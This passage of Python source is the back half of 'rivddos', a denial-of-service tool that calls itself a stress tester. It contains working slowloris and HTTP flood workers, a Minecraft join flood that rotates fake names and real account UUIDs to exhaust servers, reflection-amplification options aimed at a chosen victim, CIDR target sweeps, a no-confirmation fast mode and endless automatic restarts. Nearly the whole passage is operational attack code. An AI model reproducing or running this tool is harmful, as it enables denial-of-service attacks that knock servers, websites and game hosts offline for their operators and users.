            now = time.monotonic()
            dt = now - cap_t
            if dt >= 0.2:
                limit = kpps * 1000 * dt
                if cap_sent > limit:
                    time.sleep(min((cap_sent - limit) / (kpps * 1000), 0.5))
                cap_t = now
                cap_sent = 0


def worker_l7(spec, counters, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    (addr, port, vector, streams, timeout, seed, reqs, use_tls, host,
     binds) = spec
    random.seed(seed)
    ok = ref = un = err = 0
    last_flush = time.monotonic()

    def flush():
        nonlocal ok, ref, un, err, last_flush
        if ok or ref or un or err:
            with counters[0].get_lock():
                counters[0].value += ok
                counters[1].value += ref
                counters[2].value += un
                counters[4].value += err
                counters[5].value += ok * 128
            ok = ref = un = err = 0
            last_flush = time.monotonic()

    def make_conn(i):
        src = binds[i % len(binds)] if binds else None
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            if src:
                sk.bind((src, 0))
            sk.settimeout(timeout)
            sk.connect((addr, port))
        except (ConnectionRefusedError, ConnectionResetError):
            return None, "ref"
        except socket.timeout:
            return None, "un"
        except OSError:
            return None, "err"
        if use_tls:
            try:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sk = ctx.wrap_socket(
                    sk, server_hostname=host if not is_ip(host) else None)
            except (ssl.SSLError, OSError):
                try:
                    sk.close()
                except OSError:
                    pass
                return None, "err"
        return sk, "ok"

    def replace(i):
        nonlocal ref, un, err
        sk, kind = make_conn(i)
        if kind == "ref":
            ref += 1
        elif kind == "un":
            un += 1
        elif kind == "err":
            err += 1
        return sk

    conns = [replace(i) for i in range(streams)]
    cursor = 0
    if vector == "slowloris":
        open_b = ("GET / HTTP/1.1\r\nHost: %s\r\n" % host).encode()
        n = 0
        while not stop.value:
            for i, sk in enumerate(conns):
                if sk is None:
                    conns[i] = replace(i)
                    continue
                try:
                    sk.sendall(open_b if n < streams else
                               b"X-%d: 0\r\n" % (n % 1000))
                    n += 1
                    ok += 1
                except (ssl.SSLError, OSError):
                    err += 1
                    try:
                        sk.close()
                    except OSError:
                        pass
                    conns[i] = replace(i)
            time.sleep(1.5)
            flush()
    else:
        while not stop.value:
            for i, sk in enumerate(conns):
                if sk is None:
                    conns[i] = replace(i)
                    continue
                try:
                    sk.sendall(reqs[cursor % len(reqs)])
                    cursor += 1
                    try:
                        sk.recv(1)
                    except (socket.timeout, ssl.SSLError, OSError):
                        pass
                    ok += 1
                except (ConnectionResetError, BrokenPipeError,
                        ssl.SSLError, OSError):
                    err += 1
                try:
                    sk.close()
                except OSError:
                    pass
                conns[i] = None
            if ok + ref + un + err >= 64 \
                    or time.monotonic() - last_flush >= 0.5:
                flush()
    flush()
    for sk in conns:
        if sk:
            try:
                sk.close()
            except OSError:
                pass


def worker_mc(spec, counters, stop):
    """Minecraft join flood: handshake + login start with rotating identities.

    No root. Every join carries a fresh unique nickname and its own UUID, so
    the server cannot collapse them; with a skin pool it also resolves real
    textures, which is the expensive path on the server side.
    """
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    (addr, port, streams, hold, timeout, seed, hs_host, binds,
     names, skins, proto) = spec
    random.seed(seed)
    sel = selectors.DefaultSelector()
    pending = {}
    live = {}
    deck = NameDeck(names, seed=seed)
    ok = ref = un = err = 0
    last_flush = time.monotonic()

    def flush():
        nonlocal ok, ref, un, err, last_flush
        if ok or ref or un or err:
            with counters[0].get_lock():
                counters[0].value += ok
                counters[1].value += ref
                counters[2].value += un
                counters[4].value += err
                counters[5].value += ok * 220
            ok = ref = un = err = 0
            last_flush = time.monotonic()

    def open_one():
        src = binds[(len(pending) + len(live)) % len(binds)] if binds else None
        sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        if src:
            try:
                sk.bind((src, 0))
            except OSError:
                pass
        sk.setblocking(False)
        try:
            rc = sk.connect_ex((addr, port))
        except OSError:
            err += 1
            sk.close()
            return False
        if rc == 0 or rc in PENDING_CODES:
            pending[sk] = time.monotonic() + timeout
            sel.register(sk, selectors.EVENT_WRITE, "c")
            return True
        if rc in (errno.ECONNREFUSED, 10061):
            ref += 1
        else:
            err += 1
        sk.close()
        return False

    def greet(sk):
        nonlocal ok
        uid = skins.take() if skins else make_uuid()
        pkt = build_mc_join(hs_host, port, deck.take(), uid, proto)
        try:
            sk.sendall(pkt)
            ok += 1
        except (BlockingIOError, OSError):
            err += 1
            return False
        return True

    while not stop.value:
        while len(pending) + len(live) < streams:
            if not open_one():
                break
        try:
            events = sel.select(0.05)
        except OSError:
            events = []
        now = time.monotonic()
        for key, _mask in events:
            sk = key.fileobj
            if sk in pending:
                pending.pop(sk, None)
                try:
                    sel.unregister(sk)
                except (KeyError, ValueError):
                    pass
                soerr = sk.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
                if soerr != 0:
                    if soerr in (errno.ECONNREFUSED, 10061):
                        ref += 1
                    else:
                        un += 1
                    sk.close()
                    continue
                if greet(sk):
                    if hold > 0:
                        live[sk] = now + hold
                        sel.register(sk, selectors.EVENT_READ, "r")
                    else:
                        sk.close()
            elif sk in live:
                # drain the login/play stream so the server keeps the slot
                try:
                    sk.recv(16384)
                except (BlockingIOError, InterruptedError):
                    pass
                except OSError:
                    live.pop(sk, None)
                    try:
                        sel.unregister(sk)
                    except (KeyError, ValueError):
                        pass
                    sk.close()
        for sk, deadline in list(pending.items()):
            if now >= deadline:
                pending.pop(sk, None)
                try:
                    sel.unregister(sk)
                except (KeyError, ValueError):
                    pass
                un += 1
                sk.close()
        for sk, close_at in list(live.items()):
            if now >= close_at:
                live.pop(sk, None)
                try:
                    sel.unregister(sk)
                except (KeyError, ValueError):
                    pass
                sk.close()
        if ok + ref + un + err >= 64 or now - last_flush >= 0.5:
            flush()
    flush()
    for sk in list(pending) + list(live):
        try:
            sk.close()
        except OSError:
            pass
    sel.close()


def verdict(ok, ref, un, drop, err, vector="udp"):
    tot = ok + ref + un + drop + err
    if tot < 16:
        return "○ starting", DIM
    if drop > 0.5 * tot:
        return "● degraded — local buffers full, lower pool or size", VIOLET
    if (ref + un) > 0.5 * tot:
        return "✕ failing — majority refused (closed port / firewall)", RED
    if ok == 0:
        return "✕ failing — nothing lands", RED
    feedback = vector in L7_VECTORS or vector == MC_VECTOR
    if (ref + un) == 0:
        return ("● healthy — requests landing" if feedback else
                "● silent — packets leaving, no feedback channel"), \
            (CYAN if feedback else VIOLET)
    if ok > 0.90 * tot:
        return "● healthy — mostly landing, some refused", CYAN
    if ok > 0.50 * tot:
        return "● flaky — many refused / lost", VIOLET
    return "✕ failing — almost nothing lands", RED


_DRAW = {"w": 0, "started": False}


def draw(rate, unit, elapsed, total_b, peak, ok, ref, un, drop, err,
         vtext, vcol, kpps, kern_drop, allports=False, size=MTU):
    peak_m = max(1.0, peak)
    filled = int(30 * min(1.0, rate / (peak_m * 4)))
    bar = "█" * filled + "░" * (30 - filled)
    mm, ss = divmod(int(elapsed), 60)
    mbps = rate * size * 8 / 1000000.0 if unit == "pps" else rate * 0.0018
    l1 = "  %9.1f Mb/s %s  %8s %s sent" % (mbps, c(bar, BLUE),
                                           fmt(int(rate)), unit)
    refv = "n/a" if allports else fmt(ref)
    l2 = "  %02d:%02d · total %6.2f Gb · peak %6s · ok %7s · ref %5s · " \
         "unreach %5s · drop %5s · err %4s  %s" % (
             mm, ss, total_b / 1e9, fmt(peak), fmt(ok), refv, fmt(un),
             fmt(drop), fmt(err), c(vtext, vcol))
    if allports:
        l2 += " · ref n/a (no ICMP on all-ports)"
    if kpps is not None:
        l2 += "  · cap %dk pps" % kpps
    l2 += "  · kern-drop %s" % (fmt(kern_drop) if kern_drop is not None else "n/a")
    w = max(_DRAW["w"], len(l1) + 20, len(l2) + 30)
    _DRAW["w"] = w
    if _DRAW["started"] and sys.stdout.isatty():
        sys.stdout.write("\033[1A")
    sys.stdout.write("\r" + l1 + "\n" + l2)
    _DRAW["started"] = True
    sys.stdout.flush()


def run_once(args, t, vector, port, size, streams, processes, kpps,
             timeout, amp_target, binds, hold, run_no, names, skins, proto):
    if vector in RAW_VECTORS and not raw_available():
        print(c("  raw unavailable — run as Administrator. falling back to udp.",
                CYAN))
        vector = "udp"

    ipv6 = t.family == socket.AF_INET6
    dst = t.addr
    if vector in AMP_VECTORS and not amp_target and ipv6:
        amp_target = dst

    counters = [mp.Value("q", 0) for _ in range(6)]
    stop = mp.Value("b", False)
    procs = []

    if vector in L7_VECTORS:
        reqs = [("%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                 "Accept: */*\r\nConnection: close\r\n\r\n"
                 % ("GET", p, t.host or dst, ua)).encode()
                for p in PATH_POOL for ua in UA_POOL]
        for _ in range(processes):
            specs = (dst, port, vector, streams, timeout,
                     random.randrange(1 << 30), reqs, vector == "https",
                     t.host or dst, binds)
            procs.append(mp.Process(target=worker_l7,
                                    args=(specs, counters, stop), daemon=True))
    elif vector == MC_VECTOR:
        hs_host = t.host or dst
        for _ in range(processes):
            specs = (dst, port, streams, hold, timeout,
                     random.randrange(1 << 30), hs_host, binds,
                     names, skins, proto)
            procs.append(mp.Process(target=worker_mc,
                                    args=(specs, counters, stop), daemon=True))
    else:
        pring = None
        ring = None
        dport = 0
        if vector in ("udp", "udp-all"):
            payload = os.urandom(size if size <= 2048 else 2048)
            dport = port or 0
            if vector == "udp-all" or port is None:
                pring = [random.randint(1, 65535) for _ in range(RING_PORTS)]
            mode = "plain"
        elif vector in RAW_VECTORS:
            payload = b""
            ring = build_raw_ring(vector, dst, port or 1, size)
            mode = "raw"
        else:
            payload = b""
            ring = build_amp_ring(vector, amp_target)
            mode = "triplet"
        mmsg_on = bool(not IS_WIN and mode == "plain"
                       and pring is None and dport)
        for _ in range(processes):
            specs = (dst, vector, size, streams, kpps,
                     random.randrange(1 << 30), payload, pring, ring, mode,
                     dport, mmsg_on, binds)
            procs.append(mp.Process(target=worker_l4,
                                    args=(specs, counters, stop), daemon=True))

    print()
    print(c("  run #%d: %s -> %s:%s  (%d proc x %d streams)" % (
        run_no, vector, dst, port or "all", processes, streams), BOLD))
    for p in procs:
        p.start()

    start = time.monotonic()
    kbase = kernel_tx_drops()
    peak = 0.0
    total = 0
    bytes_total = 0
    _DRAW["w"] = 0
    _DRAW["started"] = False
    interrupted = False
    allports = port is None or vector == "udp-all"
    unit = "c/s" if vector == MC_VECTOR else "pps"

    try:
        while True:
            time.sleep(1.0)
            with counters[0].get_lock():
                ok, ref, un, dr, er, nb = (c_.value for c_ in counters)
                for cc in counters:
                    cc.value = 0
            n = ok + ref + un + dr + er
            total += n
            bytes_total += nb if vector in (MC_VECTOR,) or vector in L7_VECTORS \
                else n * size
            peak = max(peak, float(n))
            kd = kernel_tx_drops()
            kdrop = (kd - kbase) if None not in (kd, kbase) else None
            vt, vc = verdict(ok, ref, un, dr, er, vector)
            draw(float(n), unit, time.monotonic() - start, bytes_total, peak,
                 ok, ref, un, dr, er, vt, vc, kpps, kdrop, allports, size)
            if args.max_sec and time.monotonic() - start >= args.max_sec:
                break
            if not any(p.is_alive() for p in procs) \
                    and time.monotonic() - start > 3:
                break
    except KeyboardInterrupt:
        interrupted = True
    finally:
        stop.value = True
        for p in procs:
            p.join(timeout=2.0)
            if p.is_alive():
                p.terminate()
                p.join(timeout=1.0)
        with counters[0].get_lock():
            ok, ref, un, dr, er, nb = (c_.value for c_ in counters)
        n = ok + ref + un + dr + er
        total += n
        bytes_total += nb if vector in (MC_VECTOR,) or vector in L7_VECTORS \
            else n * size

    el = max(time.monotonic() - start, 0.001)
    print()
    print("  run #%d: %.1fs · %.2f Gb · peak %s %s · ok %s · ref %s · "
          "unreach %s · drop %s · err %s" % (
              run_no, el, bytes_total / 1e9, fmt(peak), unit, fmt(total),
              fmt(ref), fmt(un), fmt(dr), fmt(er)))
    return [total, ref, un, dr, er, bytes_total], interrupted


def build_parser():
    ap = argparse.ArgumentParser(
        prog="rivddos",
        description="rivddos — single-file network stress tester that never stops")
    ap.add_argument("-t", "--target", help="target IP/hostname/CIDR")
    ap.add_argument("-p", "--port", type=int, help="port (empty = all)")
    ap.add_argument("-v", "--vector", choices=ALL_VECTORS, help="vector")
    ap.add_argument("-s", "--size", type=int, help="payload bytes")
    ap.add_argument("-n", "--threads", type=int, help="streams per process")
    ap.add_argument("-P", "--processes", type=int, help="processes")
    ap.add_argument("--pool", type=int, help="socket pool (same as --threads)")
    ap.add_argument("--bind", help="comma-separated local source IPs")
    ap.add_argument("--hold", type=float, default=5.0,
                    help="mc only: seconds to keep each join open (0 = close "
                         "immediately)")
    ap.add_argument("--names", type=int, default=20000,
                    help="mc only: nickname deck size (default 20000)")
    ap.add_argument("--skins", choices=["auto", "on", "off"], default="auto",
                    help="mc only: send real account UUIDs so the server "
                         "resolves skins (auto = use the cache if present)")
    ap.add_argument("--skin-fetch", type=int, default=0, metavar="N",
                    help="resolve N real skin UUIDs into the cache, then exit")
    ap.add_argument("--proto", type=int, default=767,
                    help="mc only: protocol number (default 767 = 1.21.4)")
    ap.add_argument("--no-uuid", action="store_true",
                    help="mc only: omit the UUID (very old servers)")
    ap.add_argument("--kpps", type=int, help="cap rate in thousand pps")
    ap.add_argument("--tls", choices=["on", "off"], help="TLS for http")
    ap.add_argument("--timeout", type=float, default=5.0,
                    help="connect/read timeout seconds")
    ap.add_argument("--amp-target", help="send amplification directly here")
    ap.add_argument("--no-restart", action="store_true",
                    help="stop after one run instead of restarting")
    ap.add_argument("--runs", type=int, default=0, help="stop after N runs")
    ap.add_argument("--restart-delay", type=float, default=1.0,
                    help="seconds between runs (default 1)")
    ap.add_argument("--probe-only", action="store_true",
                    help="probe ports and exit")
    ap.add_argument("--no-probe", action="store_true", help="skip the probe")
    ap.add_argument("--no-cdn", action="store_true", help="skip the CDN check")
    ap.add_argument("-f", "--fast", action="store_true",
                    help="no probe, no CDN, no confirm — straight to max")
    ap.add_argument("-y", action="store_true", help="accept all defaults")
    ap.add_argument("-M", "--max", action="store_true",
                    help="max defaults, no prompts, no probe")
    ap.add_argument("--no-color", action="store_true", help="plain output")
    ap.add_argument("--max-sec", type=float, default=0,
                    help="seconds per run, 0 = forever")
    ap.add_argument("--version", action="version", version="rivddos " + VERSION)
    return ap


def main():
    args = build_parser().parse_args()
    setup_color(args.no_color)
    set_title("rivddos v" + VERSION)
    banner()

    if args.skin_fetch:
        fetch_skins(args.skin_fetch)
        return

    auto = args.y or args.max or args.fast
    if args.fast or args.max:
        args.no_probe = True
        args.no_cdn = True

    raw_t = args.target
    if not raw_t and not auto:
        raw_t = ask(c(" target (IP, hostname, CIDR): ", CYAN), "")
    if not raw_t:
        print(c("  no target given — exiting.", DIM))
        return
    t = parse_target(raw_t)
    if t is None:
        print(c("  invalid target: " + raw_t, CYAN))
        return

    port = args.port
    if t.is_host and port is None and not t.addrs and not args.no_cdn:
        srv = lookup_srv(t.host)
        if srv:
            sname, sport = srv
            t2 = parse_target(sname)
            if t2:
                t = t2
            t.port = sport
            port = sport
            print(c("  port auto: %d" % sport, CYAN))

    if t.port is not None and port is None:
        port = t.port
    if not resolve(t):
        return
    if t.addrs:
        print(c("  CIDR: %d addresses, rotating per packet" % len(t.addrs), DIM))

    if port is None and not t.addrs and not auto:
        v = ask(c(" port [Enter = all 65535]: ", CYAN), "")
        port = int(v) if v.isdigit() and 1 <= int(v) <= 65535 else None
    print(c(PORT_LEGEND, DIM))

    if not auto:
        print(HELP_PANEL)

    vector = args.vector
    if not vector and not auto:
        sug = suggest_vector(port or 0)
        v = ask(c(" vector [Enter = %s]: " % sug, CYAN), "")
        vector = v if v in ALL_VECTORS else sug
        if C.on:
            clear_lines(HELP_PANEL.count("\n") + 2)
    if not vector:
        vector = "udp-all" if port is None else suggest_vector(port)

    if args.tls == "on" and vector == "http":
        vector = "https"
    elif args.tls == "off" and vector == "https":
        vector = "http"
    if vector in L7_VECTORS or vector == MC_VECTOR:
        if port is None:
            port = 25565 if vector == MC_VECTOR else 80
            print(c("  this vector needs a port — using %d." % port, DIM))
    if vector in AMP_VECTORS and t.family == socket.AF_INET6 and not args.amp_target:
        print(c("  amplification is IPv4 only — going direct.", DIM))

    size = args.size or MTU
    if vector in AMP_VECTORS:
        size = 232 if vector == "ntp" else 40
    if vector == "icmp":
        size = min(size, 600)
    size = max(16, min(size, MAX_SIZE))

    if vector == MC_VECTOR:
        d_streams = 400
        d_procs = min(CORES, 4)
    elif vector == "slowloris":
        d_streams = 96
        d_procs = 1
    elif vector in L7_VECTORS:
        d_streams = 4
        d_procs = min(CORES, 8)
    else:
        d_streams = 8
        d_procs = min(CORES, 8)

    streams = args.threads or args.pool
    if streams is None:
        if auto:
            streams = d_streams
        else:
            streams = ask_int(c(" streams per process [Enter = %d]: " % d_streams,
                                CYAN), d_streams, 1, 512)
    processes = args.processes
    if processes is None:
        if auto:
            processes = d_procs
        else:
            processes = ask_int(c(" processes [Enter = %d]: " % d_procs,
                                  CYAN), d_procs, 1, 32)
    streams = max(1, min(streams, 512))
    processes = max(1, min(processes, 32))

    binds = []
    if args.bind:
        for chunk in args.bind.split(","):
            chunk = chunk.strip()
            if is_ip(chunk):
                binds.append(chunk)
            else:
                print(c("  ignoring bad bind: " + chunk, DIM))

    if not args.no_probe and not t.addrs:
        opened = run_probe(t, port)
        if args.probe_only:
            return
        if not opened:
            if vector in ("udp", "syn", "ack", "icmp") or vector == MC_VECTOR:
                print(c("  everything closed — switching to udp-all", CYAN))
                vector = "udp-all"
                port = None

    if not args.no_cdn and t.is_host and not t.addrs:
        if cdn_check(t.host, 443 if vector == "https" else 80):
            print(c("  proxied by a CDN — this run hits the shield, not the "
                    "origin.", VIOLET))

    if args.probe_only:
        return

    skins = SkinBook([])
    names = max(8, min(args.names, 200000))
    proto = 767 if args.no_uuid else max(4, min(args.proto, 999))
    if vector == MC_VECTOR:
        skins = load_skins(args.skins != "off")
        if args.skins == "off":
            print(c("  skins off — every join gets a random UUID (Steve).", DIM))
        elif len(skins):
            print(c("  skins on — %d real UUIDs in the pool, %d unique names. "
                    % (len(skins), names), VIOLET))
        else:
            print(c("  no skin cache — random names only. build one with "
                    "--skin-fetch 3000", DIM))

    print()
    print(c("  ── summary ─────────────────────────────", BOLD))
    print("  address : %s:%s" % (t.addr, port or "all"))
    print("  vector  : %s" % vector)
    print("  size    : %d B" % size)
    print("  engines : %d proc x %d streams" % (processes, streams))
    if vector == MC_VECTOR:
        print("  names   : %d unique, rotating, no repeats" % names)
        print("  proto   : %d%s" % (proto, " (no uuid)" if args.no_uuid else ""))
        if hold > 0 if False else args.hold > 0:
            print("  hold    : %.0f s per join" % args.hold)
    if binds:
        print("  sources : %d local IPs" % len(binds))
    if args.max_sec:
        print("  limit   : %.0f s per run, then restart" % args.max_sec)
    print(c("  Ctrl+C — stop", DIM))
    print()

    if not auto:
        if ask(c("  start? [Enter = yes] ", CYAN), "y").lower() in ("n", "no"):
            print(c("  cancelled.", DIM))
            return

    totals = [0] * 6
    runs = 0
    cursor_hide()
    try:
        while True:
            runs += 1
            stats, interrupted = run_once(
                args, t, vector, port, size, streams, processes, args.kpps,
                args.timeout, args.amp_target, binds, args.hold, runs,
                names, skins, proto)
            for i in range(6):
                totals[i] += stats[i]
            if interrupted:
                break
            if args.runs and runs >= args.runs:
                break
            if args.no_restart:
                break
            print(c("  restarting in %.1fs — run #%d" %
                    (args.restart_delay, runs + 1), DIM))
            try:
                time.sleep(args.restart_delay)
            except KeyboardInterrupt:
                break
    finally:
        cursor_show()

    el_note = "runs %d" % runs
    print()
    print(c("  ═══ FINISHED ═══", BOLD))
    print("  %s · total %.2f Gb · ok %s · ref %s · unreach %s · drop %s · err %s"
          % (el_note, totals[5] / 1e9, fmt(totals[0]), fmt(totals[1]),
             fmt(totals[2]), fmt(totals[3]), fmt(totals[4])))
    vt, vc = verdict(totals[0], totals[1], totals[2], totals[3], totals[4],
                     vector)
    print(c("  " + vt, vc))


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        cursor_show()
        print()
    except (EOFError, OSError) as e:
        cursor_show()
        print(c("  stopped: %s" % e, DIM))
